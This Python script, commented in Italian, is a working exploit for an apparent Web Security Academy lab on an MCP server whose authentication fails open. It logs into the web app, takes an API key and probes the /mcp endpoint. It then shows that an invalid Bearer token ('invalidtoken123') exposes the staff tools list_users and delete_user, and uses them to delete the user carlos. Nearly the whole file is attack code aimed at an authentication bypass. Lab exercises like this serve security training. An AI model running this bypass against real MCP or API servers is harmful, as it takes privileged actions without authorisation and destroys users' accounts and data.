#!/usr/bin/env python3
"""
LAB 4 — MCP server authentication fails open

Obiettivo: eliminare l'utente carlos sfruttando la gestione fail-open dei token non riconosciuti.

Vulnerabilità: quando il server riceve un Bearer token non valido,
invece di rifiutare la richiesta ricade su un'identità staff di default,
esponendo i tool riservati (list_users, delete_user).

Uso:
    python lab4_auth_fails_open.py https://<ID>.web-security-academy.net
"""

import argparse
import json
import re

import requests

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def parse_mcp(resp):
    """Estrae il payload JSON-RPC dalla risposta (JSON o SSE)."""
    text = resp.text
    data_lines = [l[5:].strip() for l in text.splitlines() if l.startswith("data:")]
    payload = data_lines[-1] if data_lines else text
    try:
        return json.loads(payload)
    except ValueError:
        return {"_raw": text}


def mcp(session, base, body, auth=None):
    """Invia una richiesta JSON-RPC all'endpoint /mcp con eventuale Bearer token."""
    headers = dict(MCP_HEADERS)
    if auth is not None:
        headers["Authorization"] = "Bearer " + auth
    resp = session.post(base + "/mcp", headers=headers, data=json.dumps(body))
    return resp, parse_mcp(resp)


def tool_text(parsed):
    """Restituisce il testo dei contenuti o l'errore JSON-RPC."""
    res = parsed.get("result")
    if res and "content" in res:
        return "\n".join(c.get("text", "") for c in res["content"])
    return json.dumps(parsed.get("error", parsed))


def web_login(session, base, username, password):
    """Esegue l'autenticazione web gestendo il token CSRF."""
    page = session.get(base + "/login").text
    m = re.search(r'name="csrf" value="([^"]+)"', page)
    if not m:
        raise RuntimeError("Token CSRF non trovato nella pagina di login")
    data = {"csrf": m.group(1), "username": username, "password": password}
    return session.post(base + "/login", data=data)


def read_api_key(session, base):
    """Estrae la API key dalla pagina /my-account dell'utente autenticato."""
    acct = session.get(base + "/my-account").text
    m = re.search(r"API Key is:\s*([A-Za-z0-9]{20,})", acct)
    if not m:
        raise RuntimeError("API key non trovata su /my-account (login fallito?)")
    return m.group(1)


def lab_status(session, base):
    """Verifica lo stato del laboratorio ('solved', 'notsolved', 'unknown')."""
    home = session.get(base + "/").text
    m = re.search(r"widgetcontainer-lab-status is-(solved|notsolved)", home)
    return m.group(1) if m else "unknown"


def rpc_initialize(rid=1):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "initialize",
        "params": {
            "protocolVersion": "2025-06-18",
            "capabilities": {},
            "clientInfo": {"name": "demo-exploit", "version": "1.0"},
        },
    }


def rpc_tools_list(rid=2):
    return {"jsonrpc": "2.0", "id": rid, "method": "tools/list", "params": {}}


def rpc_tools_call(name, arguments, rid=3):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "tools/call",
        "params": {"name": name, "arguments": arguments},
    }


INVALID_TOKEN = "invalidtoken123"


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 4 - auth fails open")
    ap.add_argument("url", help="URL base del lab")
    ap.add_argument("--user", default="wiener", help="username web (default: wiener)")
    ap.add_argument("--password", default="peter", help="password web (default: peter)")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Passo 1: autenticazione web e recupero della API key di riferimento.
    print("[*] Login web come", args.user, "e lettura API key ...")
    web_login(s, base, args.user, args.password)
    valid_key = read_api_key(s, base)
    print(f"    API key valida di {args.user}: {valid_key}")

    # Passo 2: verifica del comportamento fail-open confrontando tre stati di autenticazione.
    print("\n[*] Prova del fail-open su initialize:")
    r_none, _ = mcp(s, base, rpc_initialize(), auth=None)
    r_valid, _ = mcp(s, base, rpc_initialize(), auth=valid_key)
    r_inval, _ = mcp(s, base, rpc_initialize(), auth=INVALID_TOKEN)
    print(
        f"    a) senza token      -> HTTP {r_none.status_code}  (atteso 401, rifiutato)"
    )
    print(f"    b) API key valida   -> HTTP {r_valid.status_code}  (normale)")
    print(
        f"    c) token INVALIDO   -> HTTP {r_inval.status_code}  (se 200 = FAIL OPEN)"
    )

    if r_inval.status_code != 200:
        print("[!] Il token invalido non è stato accettato — fail-open non confermato.")
        return

    # Passo 3: enumerazione dei tool esposti con il token non valido.
    _, tools = mcp(s, base, rpc_tools_list(), auth=INVALID_TOKEN)
    names = [t["name"] for t in tools.get("result", {}).get("tools", [])]
    print(f"\n[+] Tool visibili col token invalido: {names}")
    print(
        "    -> compaiono i tool staff 'list_users' e 'delete_user': fail-open confermato."
    )

    # Passo 4: rimozione dell'utente target tramite il tool riservato.
    print("\n[*] delete_user(carlos) con il token INVALIDO ...")
    _, res = mcp(
        s,
        base,
        rpc_tools_call("delete_user", {"username": "carlos"}, rid=4),
        auth=INVALID_TOKEN,
    )
    print(f"    risposta del tool: {tool_text(res)}")

    status = lab_status(s, base)
    print(f"[+] Stato del lab: {status}")
    if status == "solved":
        print("\n==> LAB 4 RISOLTO: carlos eliminato con un token non valido.")
    else:
        print("\n[!] Lab non ancora 'solved' — verifica manualmente.")


if __name__ == "__main__":
    main()
